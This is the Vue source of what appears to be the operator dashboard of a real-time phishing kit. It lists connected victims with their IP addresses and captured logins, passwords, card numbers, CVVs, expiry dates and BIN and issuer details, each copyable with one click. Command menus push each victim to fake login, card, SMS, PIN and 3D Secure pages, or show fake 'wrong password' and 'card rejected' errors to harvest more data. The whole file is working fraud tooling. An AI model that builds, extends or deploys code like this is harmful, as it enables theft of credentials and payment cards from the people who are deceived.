<template>
  <div class="nx-monitor-v3 modern-compact-ui">
    <header class="monitor-header">
      <div class="header-left">
        <div class="brand">控制台 <span class="version">V3.0</span></div>
        <div class="stat-group">
          <div class="stat-item" :class="isWsConnected ? 'online' : 'offline'">
            <span class="dot"></span> {{ isWsConnected ? '实时连接中' : '连接已断开' }}
          </div>
          <div class="stat-item">
            <i class="el-icon-monitor"></i> 活跃终端: <span class="highlight">{{ onlineCount }}</span>
          </div>
        </div>
      </div>
      <div class="header-right">
        <el-button size="mini" type="danger" icon="el-icon-delete" @click="handleDeleteOfflineData">清理冗余</el-button>
        <el-divider direction="vertical"></el-divider>
        <i class="el-icon-refresh action-icon" @click="handleRefresh"></i>
        <i class="el-icon-full-screen action-icon" @click="toggleFullScreen"></i>
      </div>
    </header>

    <main class="monitor-body">
      <transition-group name="staggered-list" tag="div" class="user-grid">
        <div v-for="user in userList" :key="user.sessionId" class="compact-card list-complete-item">
          <div class="col-meta">
            <div class="meta-id">
              <span class="label">编号:</span>
              <span class="val">{{ user.sessionId.split('-')[1] || user.sessionId.slice(-4) }}</span>
            </div>
            <div class="meta-time">{{ user.relativeTime || '刚刚' }}前</div>
          </div>

          <div class="col-content">
            <div class="row-top">
              <div
                class="card-type-tag"
                :class="getCardTypeClass(user)"
                @click="toggleCardDetail(user)"
              >
                <i class="el-icon-bank-card"></i>
                <span class="type-text">{{ getCardTypeText(user) }}</span>
              </div>
              <div
                class="pill business-pill clickable-copy"
                @click="copyToClipboard(getCardLevel(user), '卡级')"
                title="点击复制内容"
                v-if="getCardLevel(user)"
              >
                {{ getCardLevel(user) }}
              </div>
              <div
                class="pill business-pill clickable-copy"
                @click="copyToClipboard(getCardIssuer(user), '银行名')"
                title="点击复制内容"
                v-if="getCardIssuer(user)"
              >
                {{ getCardIssuer(user) }}
              </div>
              <div class="pill ip-pill">
                <i class="el-icon-location-information"></i> {{ user.userIp }}
              </div>

              <template v-for="(val, key) in getLatestBusinessData(user)">
                <div
                  class="pill business-pill clickable-copy"
                  @click="copyToClipboard(val, translateKey(key))"
                  title="点击复制内容"
                  :key="key"
                >
                  <span class="p-key">{{ translateKey(key) }}:</span>
                  <span class="p-val">{{ val }}</span>
                  <i class="el-icon-document-copy copy-hint"></i>
                </div>
              </template>

              <div v-if="Object.keys(getLatestBusinessData(user)).length === 0" class="pill empty-pill">
                等待交互数据...
              </div>
            </div>

            <div class="row-bottom">
              <span class="current-status-tag">
                <i class="el-icon-loading" v-if="user.currentStatus && user.currentStatus.includes('填写')"></i>
                状态: {{ user.currentStatus || '待机' }}
              </span>

              <span class="path-chain">
                <template v-for="(node, idx) in user.pageLink">
                  <el-popover
                    placement="top"
                    width="300"
                    trigger="click"
                    popper-class="history-popover"
                    :key="'popover-' + idx"
                  >
                    <div class="popover-content">
                      <div class="popover-title">{{ node.page }} - 数据详情</div>
                      <div v-for="(snap, sIdx) in node.dataList" :key="sIdx" class="pop-snap-item">
                        <div class="snap-time">记录时间: {{ formatTime(snap._updateTime) }}</div>
                        <div v-for="(v, k) in filterBusinessData(snap)" :key="k" class="snap-row" @click="copyToClipboard(v, k)">
                          <span class="k">{{ translateKey(k) }}:</span>
                          <span class="v">{{ v }}</span>
                        </div>
                      </div>
                      <div v-if="node.dataList.length === 0" class="empty-text">该页面暂无具体输入记录</div>
                    </div>
                    <span slot="reference" class="path-node" :class="{'is-last': idx === user.pageLink.length - 1}">
                      {{ node.page }}({{node.dataList.length}}条数据)
                    </span>
                  </el-popover>
                  <i v-if="idx < user.pageLink.length - 1" class="el-icon-arrow-right" :key="'arrow'+idx"></i>
                </template>
              </span>
            </div>
          </div>

          <div class="col-ops">
            <div class="operation-group">
              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)" class="margin-right-10">
                <el-button-group>
                  <el-button size="mini" type="primary" icon="el-icon-position">跳转控制</el-button>
                  <el-button size="mini" type="primary" class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown">
                  <el-dropdown-item
                    v-for="opt in jumpOptions"
                    :key="opt.label"
                    :command="opt.command"
                    :divided="opt.divided"
                    :class="opt.customClass"
                  >
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>

              <el-dropdown trigger="click" @command="(cmd) => handleCommand(cmd, user)">
                <el-button-group>
                  <el-button size="mini" type="warning" plain icon="el-icon-warning-outline">拒绝/错误</el-button>
                  <el-button size="mini" type="warning" plain class="dropdown-arrow-btn">
                    <i class="el-icon-arrow-down"></i>
                  </el-button>
                </el-button-group>
                <el-dropdown-menu slot="dropdown" class="monitor-dropdown danger-menu">
                  <el-dropdown-item
                    v-for="opt in rejectOptions"
                    :key="opt.label"
                    :command="opt.command"
                    :divided="opt.divided"
                    :class="opt.customClass"
                  >
                    <i :class="opt.icon"></i> {{ opt.label }}
                  </el-dropdown-item>
                </el-dropdown-menu>
              </el-dropdown>
            </div>

            <div class="icon-actions">
              <i class="el-icon-time icon-btn" @click="toggleDetails(user)" title="展开/收起完整历史"></i>
              <i class="el-icon-delete icon-btn disconnect" @click="confirmDisconnect(user)" title="断开连接"></i>
            </div>
          </div>

          <el-collapse-transition>
            <div v-if="user.showDetails" class="expanded-history-panel">
              <el-timeline size="small">
                <el-timeline-item v-for="(node, nIdx) in user.pageLink" :key="nIdx" :timestamp="formatTime(node.entryTime)">
                  <div class="node-detail">
                    <span class="node-page">{{ node.page }}</span>
                    <div class="snapshot-mini-list">
                      <div v-for="(snapshot, sIdx) in node.dataList" :key="sIdx" class="mini-snapshot" v-if="hasRealData(snapshot)">
                        <span class="snap-time">[{{ formatTime(snapshot._updateTime) }}]</span>
                        <span v-for="(v, k) in filterBusinessData(snapshot)" :key="k" class="snap-kv" @click="copyToClipboard(v, k)">
                          {{ translateKey(k) }}: {{ v }}
                        </span>
                      </div>
                    </div>
                  </div>
                </el-timeline-item>
              </el-timeline>
            </div>
          </el-collapse-transition>
        </div>
      </transition-group>

      <el-empty v-if="userList.length === 0" description="等待终端接入..." :image-size="120"></el-empty>
    </main>

    <!-- 移除dialog，改为下方固定展示卡片详情（非弹窗） -->
    <div class="card-detail-panel" v-if="activeCardData">
      <!-- 顶部校验提示 -->
      <div class="verify-tip" v-if="!isCardVerified">
        此号码暂未通过校验规则
      </div>

      <div class="premium-body">
        <!-- 卡样式切换标签 -->
        <div class="card-style-tabs">
          编号: 1
          <el-button
            type="primary"
            size="mini"
            plain
            @click="currentCardStyle = 'normal'"
            :class="{active: currentCardStyle === 'normal'}"
          >
            卡样式(常规)
          </el-button>
          <el-button
            type="default"
            size="mini"
            plain
            @click="currentCardStyle = 'simple'"
            :class="{active: currentCardStyle === 'simple'}"
          >
            卡样式(精简)
          </el-button>
          <!-- 关闭按钮 -->
          <el-button
            type="text"
            size="mini"
            icon="el-icon-close"
            @click="closeCardDetail"
            class="close-card-btn"
          >
            关闭详情
          </el-button>
        </div>

        <!-- 卡片+右侧信息布局（规整排版） -->
        <div class="card-info-row">
          <!-- 卡片展示区（优化宽高+IC芯片+加粗卡号） -->
          <div class="card-visual-section">
            <div class="real-physical-card">
              <div class="inner-shine"></div>
              <!-- 金融IC卡安全芯片（替换图片，纯样式实现，更真实） -->
              <div class="card-ic-chip">
                <div class="chip-inner"></div>
              </div>
              <!-- 卡片右侧品牌 -->
              <div class="card-right-brand">{{ activeCardData.brand || 'VISA' }}</div>

              <!-- 卡号（加粗+更显眼） -->
              <div class="card-number-display">
                {{ formatCardNumber(activeCardData.card_number) || '•••• •••• •••• ••••' }}
              </div>

              <!-- 卡片底部信息 -->
              <div class="card-footer-info">
                <div class="info-block">
                  <span class="label">Card Holder</span>
                  <span class="value">{{ activeCardData.card_holder || 'jhbdgashj' }}</span>
                </div>
                <div class="info-block">
                  <span class="label">CVV</span>
                  <span class="value">{{ activeCardData.cvv || '000' }}</span>
                </div>
                <div class="info-block">
                  <span class="label">Expires</span>
                  <span class="value">{{ activeCardData.expiry_date || '02/36' }}</span>
                </div>
              </div>
            </div>
          </div>

          <!-- 右侧BIN信息区（规整布局） -->
          <div class="bin-info-section">
            <div class="bin-info-item" v-for="(item, idx) in binInfoList" :key="idx">
              <span class="bin-label">{{ item.label }}</span>
              <span class="bin-value">{{ getBinValue(item.key) }}</span>
            </div>
            <div class="bin-action">
              <a href="javascript:;" class="bin-link" @click="goToBinChecker(activeCardData.bin)">
                跳转查看BIN详情
              </a>
            </div>
          </div>
        </div>

        <!-- 浏览器UA + 设备详情（规整样式） -->
        <div class="device-info-row">
          <div class="info-item">
            <span class="info-label">浏览器UA</span>
            <span class="info-value">{{ activeCardData.ua || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36' }}</span>
          </div>
          <div class="info-item">
            <span class="info-label">设备详情</span>
            <span class="info-value">{{ activeCardData.deviceInfo || '{"标签":"pc","是否为PC":true,"平台":"win32","类型":"chrome","是否为iOS":false,"宽度":2560,"高度":1323,"是否为迷你":false,"前缀":"webkit","屏幕尺寸":"full","版本":"537.36","是否为移动设备":false,"是否为安卓":false}' }}</span>
          </div>
        </div>
      </div>
    </div>

    <el-dialog title="远程URL指派" :visible.sync="redirectDialogVisible" width="380px">
      <el-form label-position="top">
        <el-form-item label="请输入目标页面路径">
          <el-input v-model="redirectUrl" placeholder="/login_auth.html" clearable>
            <template slot="prepend">URL</template>
          </el-input>
        </el-form-item>
      </el-form>
      <div slot="footer">
        <el-button size="small" @click="redirectDialogVisible = false">取消</el-button>
        <el-button size="small" type="primary" @click="executeRedirect">确认跳转</el-button>
      </div>
    </el-dialog>
  </div>
</template>

<script>
import SockJS from 'sockjs-client';
import Stomp from 'stompjs';

export default {
  name: 'TrackerMonitorV3',
  data() {
    return {
      userList: [],
      currentCardStyle: 'normal',
      isCardVerified: false,
      isWsConnected: false,
      stompClient: null,
      onlineCount: 0,
      redirectDialogVisible: false,
      redirectUrl: '',
      activeUser: null,
      timer: null,
      activeCardData: null, // 不再是弹窗状态，直接控制下方面板显示
      binInfoList: [
        { label: 'BIN/IIN', key: 'bin' },
        { label: '卡牌', key: 'brand' },
        { label: '卡的种类', key: 'type' },
        { label: '卡级', key: 'level' },
        { label: '发行人名称/银行', key: 'issuer' }
      ],
      jumpOptions: [
        { label: '登录页', command: 'to_login', icon: 'el-icon-user' },
        { label: '账单页/信息页', command: 'to_billing', icon: 'el-icon-bank-card' },
        { label: '填卡页', command: 'to_card', icon: 'el-icon-edit-outline' },
        { label: '验证码验证', command: 'to_sms', icon: 'el-icon-message' },
        { label: '登录验证码验证', command: 'to_login_sms', icon: 'el-icon-mobile-phone' },
        { label: 'APP验证', command: 'to_app', icon: 'el-icon-set-up' },
        { label: 'PING验证', command: 'to_pin', icon: 'el-icon-cpu' },
        { label: '运通CVV验证', command: 'to_amex', icon: 'el-icon-key' },
        { label: '拨号验证', command: 'to_call', icon: 'el-icon-phone-outline' },
        { label: '3D Secure验证', command: 'to_3d', icon: 'el-icon-lock' },
        { label: '解除使用限制页', command: 'to_unlock', icon: 'el-icon-unlock' },
        { label: '跳转完成', command: 'to_success', icon: 'el-icon-circle-check', customClass: 'text-success' },
        { label: '手动输入URL', command: 'Redirect', icon: 'el-icon-link', divided: true }
      ],
      rejectOptions: [
        { label: '账号密码错误', command: 'err_login', icon: 'el-icon-circle-close' },
        { label: '拒绝卡号', command: 'err_card', icon: 'el-icon-warning' },
        { label: '验证码错误', command: 'err_sms', icon: 'el-icon-chat-dot-square' },
        { label: '登录验证码错误', command: 'err_login_sms', icon: 'el-icon-error', divided: true },
        { label: 'APP认证失败', command: 'err_app', icon: 'el-icon-remove-outline' },
        { label: 'PIN码错误', command: 'err_pin', icon: 'el-icon-monitor' },
        { label: '运通AMEX码错误', command: 'err_amex', icon: 'el-icon-key' },
        { label: '拨号认证错误', command: 'err_call', icon: 'el-icon-phone' },
        { label: '3D Secure验证错误', command: 'err_3d', icon: 'el-icon-circle-close' },
        { label: '解除使用限制错误', command: 'err_unlock', icon: 'el-icon-warning-outline' },
        { label: '强制切断连接', command: 'disconnect', icon: 'el-icon-switch-button', customClass: 'text-danger', divided: true }
      ]
    };
  },
  created() {
    this.initWebSocket();
    this.startTimeTick();
  },
  beforeDestroy() {
    this.timer && clearInterval(this.timer);
    this.stompClient && this.stompClient.disconnect();
  },
  methods: {
    // 时间戳更新，显示相对时间
    startTimeTick() {
      this.timer = setInterval(() => {
        const now = new Date().getTime();
        this.userList.forEach(user => {
          if (!user.updateTime) return;
          const diff = Math.floor((now - new Date(user.updateTime).getTime()) / 1000);
          let display = '';
          if (diff < 60) display = `${diff}秒`;
          else if (diff < 3600) display = `${Math.floor(diff / 60)}分钟`;
          else if (diff < 86400) display = `${Math.floor(diff / 3600)}小时`;
          else display = `${Math.floor(diff / 86400)}天`;
          this.$set(user, 'relativeTime', display);
        });
      }, 1000);
    },

    // 复制到剪贴板
    copyToClipboard(text, label) {
      if (!text) return this.$message.warning(`暂无${label}可复制`);
      try {
        navigator.clipboard.writeText(text).then(() => {
          this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
        });
      } catch (e) {
        // 兼容低版本浏览器
        const input = document.createElement('textarea');
        input.value = text;
        document.body.appendChild(input);
        input.select();
        document.execCommand('copy');
        document.body.removeChild(input);
        this.$message({ message: `${label} 已成功复制到剪贴板`, type: 'success', duration: 1500 });
      }
    },

    // 初始化WebSocket连接
    initWebSocket() {
      const adminId = 'ADM-' + Math.random().toString(36).substr(2, 4).toUpperCase();
      const socketUrl = 'http://localhost:8080/ws/tracker?session-id=' + adminId;
      const socket = new SockJS(socketUrl);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;

      this.stompClient.connect({ 'session-id': adminId }, () => {
        this.isWsConnected = true;
        this.stompClient.subscribe('/topic/updates', (msg) => this.updateUserList(JSON.parse(msg.body)));
        this.stompClient.subscribe('/topic/online_stats', (msg) => {
          this.onlineCount = JSON.parse(msg.body).frontOnline || 0;
        });
        this.stompClient.send("/app/request_history", {}, "{}");
        this.stompClient.send("/app/request_online_stats", {}, "{}");
      }, () => {
        this.isWsConnected = false;
        setTimeout(() => this.initWebSocket(), 5000);
      });
    },

    // 更新用户列表
    updateUserList(data) {
      const sid = data.sessionId || data.session_id;
      if (data.event === 'Offline') {
        this.userList = this.userList.filter(u => u.sessionId !== sid);
        // 若当前激活的卡片是离线用户，关闭详情
        if (this.activeUser && this.activeUser.sessionId === sid) {
          this.activeCardData = null;
          this.activeUser = null;
        }
        return;
      }

      const index = this.userList.findIndex(u => u.sessionId === sid);
      const showDetails = index > -1 ? this.userList[index].showDetails : false;
      const cardData = data.businessPreview || {};
      const binDetail = cardData.binDetail ? (typeof cardData.binDetail === 'string' ? JSON.parse(cardData.binDetail) : cardData.binDetail) : {};
      // 获取设备详情
      const deviceDetails = this.getDeviceDetails(data.userAgent || '');

      const updatedUser = {
        ...JSON.parse(JSON.stringify(data)),
        sessionId: sid,
        showDetails,
        cardInfo: {
          card_number: cardData.card_number,
          type: binDetail.type,
          level: binDetail.level,
          brand: binDetail.brand,
          bin: cardData.bin || '498020',
          issuer: binDetail.issuer?.name || 'SUMITOMO MITSUI CARD COMPANY,LTD.',
          card_holder: cardData.card_holder,
          cvv: cardData.cvv,
          expiry_date: cardData.expiry_date,
          ...deviceDetails
        }
      };

      if (index > -1) {
        this.userList.splice(index, 1, updatedUser);
      } else {
        this.userList.unshift(updatedUser);
      }
    },

    // 获取最新业务数据
    getLatestBusinessData(user) {
      const result = {};
      if (user.businessPreview) return user.businessPreview;
      if (!user.pageLink) return result;

      [...user.pageLink].reverse().forEach(node => {
        if (node.dataList) {
          [...node.dataList].reverse().forEach(snap => {
            Object.keys(snap).forEach(key => {
              if (!key.startsWith('_') && !result[key] && snap[key]) {
                result[key] = snap[key];
              }
            });
          });
        }
      });
      return result;
    },

    // 字段翻译
    translateKey(key) {
      const maps = {
        'username': '用户名',
        'password': '密码',
        'card_number': '卡号',
        'cvv': 'CVV',
        'expiry_date': '有效期',
        'phone': '手机'
      };
      return maps[key] || key;
    },

    // 展开/收起历史详情
    toggleDetails(user) {
      this.$set(user, 'showDetails', !user.showDetails);
    },

    // 处理下拉框指令
    handleCommand(cmd, user) {
      if (cmd === 'Redirect') {
        this.$prompt('请输入跳转目标 URL', '手动跳转', {
          confirmButtonText: '执行跳转',
          cancelButtonText: '取消'
        }).then(({ value }) => {
          this.sendRemoteCommand(user.sessionId, 'Redirect', value);
        }).catch(() => {});
      } else if (cmd === 'disconnect') {
        this.$confirm('确定切断该会话连接吗?', '警告', { type: 'error' }).then(() => {
          this.stompClient.send("/app/disconnect", {}, user.sessionId);
        }).catch(() => {});
      } else {
        this.sendRemoteCommand(user.sessionId, cmd);
      }
    },

    // 发送远程指令
    sendRemoteCommand(sessionId, command, value = null) {
      if (!this.stompClient) return;
      this.stompClient.send("/app/send_command", {}, JSON.stringify({
        session_id: sessionId,
        event: command,
        target_url: value
      }));
      this.$message.success(`指令 [${command}] 已下发`);
    },

    // 执行URL跳转
    executeRedirect() {
      if (!this.activeUser) return this.$message.warning('请选择目标终端');
      this.stompClient.send("/app/send_command", {}, JSON.stringify({
        event: 'Redirect',
        session_id: this.activeUser.sessionId,
        target_url: this.redirectUrl
      }));
      this.redirectDialogVisible = false;
      this.$message.success('指令已送达终端');
    },

    // 过滤业务数据
    filterBusinessData(snapshot) {
      const filtered = {};
      Object.keys(snapshot).forEach(key => {
        if (!key.startsWith('_')) {
          filtered[key] = snapshot[key];
        }
      });
      return filtered;
    },

    // 判断是否有真实数据
    hasRealData(snapshot) {
      return Object.keys(snapshot).some(key => !key.startsWith('_'));
    },

    // 格式化时间
    formatTime(timeStr) {
      if (!timeStr) return '--:--';
      const date = new Date(timeStr);
      return date.toTimeString().split(' ')[0];
    },

    // 跳转BIN校验页面
    goToBinChecker(bin) {
      if (!bin) {
        return this.$message.warning("暂无 BIN 号信息");
      }
      const url = `https://bincheck.io/details/${bin}`;
      window.open(url, '_blank');
    },

    // 清理离线数据
    handleDeleteOfflineData() {
      this.stompClient.send("/app/delete_offline", {}, "{}");
      this.$message.warning('正在清理全服缓存...');
    },

    // 刷新页面
    handleRefresh() {
      location.reload();
    },

    // 全屏切换
    toggleFullScreen() {
      if (!document.fullscreenElement) {
        document.documentElement.requestFullscreen().catch(err => {});
      } else {
        document.exitFullscreen().catch(err => {});
      }
    },

    // 确认断开连接
    confirmDisconnect(user) {
      this.$confirm('确定强制切断此连接？用户端将停止所有追踪。', '安全警告', { type: 'error' }).then(() => {
        this.stompClient.send("/app/disconnect", {}, user.sessionId);
      }).catch(() => {});
    },

    // 获取卡片类型样式类
    getCardTypeClass(user) {
      const cardType = user.cardInfo?.type;
      if (!user.cardInfo?.card_number) return 'empty-card';
      switch (cardType) {
        case 'CREDIT': return 'credit-card';
        case 'DEBIT': return 'debit-card';
        case 'PREPAID': return 'prepaid-card';
        default: return 'other-card';
      }
    },

    // 获取卡片类型文本
    getCardTypeText(user) {
      if (!user.cardInfo?.card_number) return '无卡信息';
      const typeMap = {
        'CREDIT': '信用卡',
        'DEBIT': '借记卡',
        'PREPAID': '预付卡'
      };
      return typeMap[user.cardInfo?.type] || user.cardInfo?.brand || '未知卡片';
    },

    // 格式化卡号
    formatCardNumber(num) {
      if (!num) return '';
      return num.replace(/\s/g, '').replace(/(\d{4})(?=\d)/g, '$1 ');
    },

    // 获取卡片级别
    getCardLevel(user) {
      return user.cardInfo?.level || '';
    },

    // 获取发卡行
    getCardIssuer(user) {
      return user.cardInfo?.issuer || '';
    },

    // 切换卡片详情显示/隐藏（替代弹窗打开）
    toggleCardDetail(user) {
      if (this.activeCardData && this.activeUser.sessionId === user.sessionId) {
        this.activeCardData = null;
        this.activeUser = null;
      } else {
        this.activeUser = user;
        this.activeCardData = user.cardInfo;
        this.isCardVerified = false; // 未校验状态
      }
    },

    // 关闭卡片详情
    closeCardDetail() {
      this.activeCardData = null;
      this.activeUser = null;
    },

    // 获取BIN信息对应值
    getBinValue(key) {
      if (!this.activeCardData) return '';
      const defaultValueMap = {
        bin: '498020',
        brand: 'VISA',
        type: 'CREDIT',
        level: 'BUSINESS',
        issuer: 'SUMITOMO MITSUI CARD COMPANY,LTD.'
      };
      return this.activeCardData[key] || defaultValueMap[key] || '未知';
    },

    // 获取设备详情
    getDeviceDetails(ua) {
      // 设备类型判断
      let deviceType = "Desktop";
      if (/Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(ua)) {
        deviceType = "Mobile/Tablet";
      }

      return {
        os: this.getOS(ua),
        browser: this.getBrowser(ua),
        resolution: `${window.screen.width}x${window.screen.height}`,
        language: navigator.language,
        platform: navigator.platform,
        deviceType: deviceType,
        ua: ua
      };
    },

    // 获取操作系统
    getOS(ua) {
      if (ua.indexOf("Win") !== -1) return "Windows";
      if (ua.indexOf("Mac") !== -1) return "MacOS";
      if (ua.indexOf("X11") !== -1) return "UNIX";
      if (ua.indexOf("Linux") !== -1) return "Linux";
      if (/iPhone|iPad|iPod/.test(ua)) return "iOS";
      if (/Android/.test(ua)) return "Android";
      return "Unknown";
    },

    // 获取浏览器（补全原代码缺失的方法）
    getBrowser(ua) {
      if (ua.indexOf("Chrome") !== -1 && ua.indexOf("Edge") === -1) return "Chrome";
      if (ua.indexOf("Firefox") !== -1) return "Firefox";
      if (ua.indexOf("Edge") !== -1) return "Edge";
      if (ua.indexOf("Safari") !== -1 && ua.indexOf("Chrome") === -1) return "Safari";
      if (ua.indexOf("IE") !== -1) return "IE";
      return "Unknown";
    }
  }
};
</script>

<style lang="scss" scoped>
.nx-monitor-v3 {
  background: #f0f2f5;
  min-height: 100vh;
  display: flex;
  flex-direction: column;

  // 头部样式
  .monitor-header {
    background: #fff;
    height: 50px;
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 0 20px;
    box-shadow: 0 1px 4px rgba(0, 0, 0, 0.1);
    position: sticky;
    top: 0;
    z-index: 100;

    .header-left {
      display: flex;
      align-items: center;
      gap: 30px;

      .brand {
        font-weight: bold;
        color: #333;

        .version {
          font-size: 10px;
          background: #eee;
          padding: 2px 5px;
          border-radius: 4px;
          margin-left: 8px;
        }
      }

      .stat-group {
        display: flex;
        gap: 15px;
        font-size: 12px;

        .dot {
          width: 8px;
          height: 8px;
          border-radius: 50%;
          background: #ff4d4f;
          display: inline-block;
          margin-right: 5px;
        }

        .online .dot {
          background: #52c41a;
          box-shadow: 0 0 5px #52c41a;
        }

        .highlight {
          font-weight: bold;
          color: #1890ff;
        }
      }
    }

    .header-right {
      .action-icon {
        margin-left: 15px;
        cursor: pointer;
        color: #999;

        &:hover {
          color: #1890ff;
        }
      }
    }
  }

  // 主体样式
  .monitor-body {
    padding: 15px;
    flex: 1;
    overflow-y: auto;

    .user-grid {
      display: flex;
      flex-direction: column;
      gap: 8px;
    }
  }

  // 卡片样式
  .compact-card {
    background: #fff;
    border: 1px solid #e8e8e8;
    border-radius: 4px;
    display: flex;
    flex-wrap: wrap;
    padding: 10px 15px;
    align-items: center;
    transition: all 0.2s;

    &:hover {
      border-color: #1890ff;
      box-shadow: 0 4px 12px rgba(0, 0, 0, 0.05);
    }

    // 元信息列
    .col-meta {
      width: 120px;
      border-right: 1px solid #f0f0f0;

      .meta-id {
        font-size: 13px;
        color: #999;

        .val {
          font-weight: bold;
          color: #333;
          margin-left: 4px;
        }
      }

      .meta-time {
        font-size: 11px;
        color: #1890ff;
        margin-top: 5px;
        font-weight: 500;
      }
    }

    // 内容列
    .col-content {
      flex: 1;
      padding: 0 20px;
      display: flex;
      flex-direction: column;
      gap: 8px;

      .row-top {
        display: flex;
        flex-wrap: wrap;
        gap: 8px;

        // 卡片类型标签
        .card-type-tag {
          display: inline-flex;
          align-items: center;
          gap: 4px;
          padding: 2px 8px;
          border-radius: 4px;
          color: #fff;
          font-size: 12px;
          cursor: pointer;
          transition: all 0.2s;

          &:hover {
            opacity: 0.9;
            transform: scale(1.02);
          }

          .type-text {
            font-weight: 500;
          }

          // 不同状态样式
          &.empty-card {
            background: #e8e8e8;
            color: #8c8c8c;
          }

          &.credit-card {
            background: #1c232d;
          }

          &.debit-card {
            background: #2c3e50;
          }

          &.prepaid-card {
            background: #37474f;
          }

          &.other-card {
            background: #546e7a;
          }
        }

        // 通用标签样式
        .pill {
          padding: 2px 10px;
          font-size: 12px;
          border-radius: 2px;
          background: #f5f5f5;
          color: #8c8c8c;
          border: 1px solid #d9d9d9;

          &.ip-pill {
            color: #1890ff;
            border-color: #91d5ff;
            background: #e6f7ff;
          }

          &.business-pill {
            background: #fff;
            border-style: dashed;
            cursor: pointer;
            transition: all 0.2s;

            .p-key {
              color: #999;
              margin-right: 4px;
            }

            .p-val {
              font-weight: bold;
              color: #333;
            }

            .copy-hint {
              margin-left: 5px;
              font-size: 10px;
              color: #bfbfbf;
              opacity: 0;
            }

            &:hover {
              border-color: #1890ff;
              color: #1890ff;

              .copy-hint {
                opacity: 1;
              }
            }
          }

          &.empty-pill {
            color: #bfbfbf;
          }
        }
      }

      .row-bottom {
        display: flex;
        align-items: center;
        gap: 12px;
        font-size: 12px;

        .current-status-tag {
          color: #fa8c16;
          background: #fff7e6;
          padding: 1px 6px;
          border-radius: 2px;
        }

        .path-chain {
          color: #bfbfbf;
          display: flex;
          align-items: center;
          gap: 5px;

          .path-node {
            cursor: pointer;
            color: #8c8c8c;
            padding: 0 4px;
            border-radius: 2px;

            &:hover {
              color: #1890ff;
              background: #e6f7ff;
            }

            &.is-last {
              color: #333;
              font-weight: bold;
            }
          }

          i {
            font-size: 10px;
          }
        }
      }
    }

    // 操作列
    .col-ops {
      display: flex;
      align-items: center;
      gap: 10px;

      .icon-actions {
        display: flex;
        gap: 12px;
        margin-left: 10px;
        border-left: 1px solid #f0f0f0;
        padding-left: 15px;

        .icon-btn {
          font-size: 16px;
          color: #bfbfbf;
          cursor: pointer;

          &:hover {
            color: #1890ff;
          }

          &.disconnect:hover {
            color: #ff4d4f;
          }
        }
      }
    }

    // 展开的历史面板
    .expanded-history-panel {
      width: 100%;
      margin-top: 15px;
      padding-top: 15px;
      border-top: 1px solid #f0f0f0;
      background: #fafafa;
      padding: 10px;

      .node-page {
        font-weight: bold;
        color: #1890ff;
        font-size: 13px;
      }

      .snapshot-mini-list {
        margin-top: 8px;

        .mini-snapshot {
          font-size: 12px;
          margin-bottom: 5px;
          color: #666;

          .snap-time {
            color: #bbb;
            margin-right: 8px;
          }

          .snap-kv {
            background: #eee;
            padding: 2px 6px;
            border-radius: 2px;
            margin-right: 5px;
            cursor: copy;

            &:hover {
              background: #1890ff;
              color: #fff;
            }
          }
        }
      }
    }
  }
}

// 操作组样式
.operation-group {
  display: flex;
  align-items: center;

  .margin-right-10 {
    margin-right: 10px;
  }

  .el-button-group {
    display: flex;

    .el-button--mini {
      padding: 7px 12px;
      height: 28px;
    }

    .dropdown-arrow-btn {
      padding: 7px 4px;
      margin-left: -1px;
      width: 22px;
    }
  }
}

// 下拉框样式
.el-dropdown-menu.monitor-dropdown {
  margin-top: 5px !important;
  padding: 5px 0;
  border: 1px solid #ebeef5;
  box-shadow: 0 2px 12px 0 rgba(0, 0, 0, 0.1);

  .el-dropdown-menu__item {
    font-size: 12px;
    padding: 0 16px;
    line-height: 32px;
    display: flex;
    align-items: center;
    color: #606266;

    i {
      margin-right: 8px;
      font-size: 14px;
      width: 14px;
      text-align: center;
    }

    &.el-dropdown-menu__item--divided {
      margin-top: 6px;
      border-top: 1px solid #ebeef5;

      &:before {
        display: none;
      }
    }

    &.text-success {
      color: #67C23A !important;

      i {
        color: #67C23A;
      }
    }

    &.text-danger {
      color: #F56C6C !important;

      i {
        color: #F56C6C;
      }
    }

    &:not(.is-disabled):hover {
      background-color: #ecf5ff;
      color: #66b1ff;
    }
  }
}

// 卡片详情面板（非弹窗，下方固定展示）
.card-detail-panel {
  background: #fff;
  border-top: 2px solid #1890ff;
  padding: 0;
  margin: 0 15px 15px;
  border-radius: 8px;
  box-shadow: 0 2px 12px rgba(0, 0, 0, 0.08);
  overflow: hidden;

  // 校验提示
  .verify-tip {
    color: #e6a23c;
    font-size: 14px;
    padding: 10px 20px;
    background: #fff7e6;
    border-bottom: 1px solid #f5f5f5;
  }

  .premium-body {
    padding: 20px;
  }

  // 卡样式切换标签（规整布局）
  .card-style-tabs {
    margin-bottom: 20px;
    font-size: 14px;
    line-height: 32px;
    display: flex;
    align-items: center;
    justify-content: space-between;

    .el-button {
      margin-left: 10px;
      &.active {
        background: #1890ff;
        color: #fff;
      }
    }

    .close-card-btn {
      margin-left: auto;
      color: #999;
      &:hover {
        color: #ff4d4f;
      }
    }
  }

  // 卡片+右侧信息布局（规整对齐）
  .card-info-row {
    display: flex;
    gap: 30px;
    align-items: center;
    justify-content: center;
  }

  // 卡片展示区（优化宽高：360x200，更紧凑；IC芯片；加粗卡号）
  .card-visual-section {
    flex: none;
  }

  .real-physical-card {
    width: 360px; /* 缩小宽高，更紧凑 */
    height: 200px;
    background: linear-gradient(135deg, #1a1a1a 0%, #333333 100%);
    border-radius: 12px;
    position: relative;
    padding: 20px;
    color: #fff;
    overflow: hidden;
    box-shadow: 0 8px 24px rgba(0, 0, 0, 0.2);

    // 金融IC卡安全芯片（纯样式实现，真实还原）
    .card-ic-chip {
      position: absolute;
      top: 20px;
      left: 20px;
      width: 40px;
      height: 32px;
      background: linear-gradient(145deg, #d4b86a 0%, #f9e272 50%, #b8860b 100%);
      border-radius: 6px;
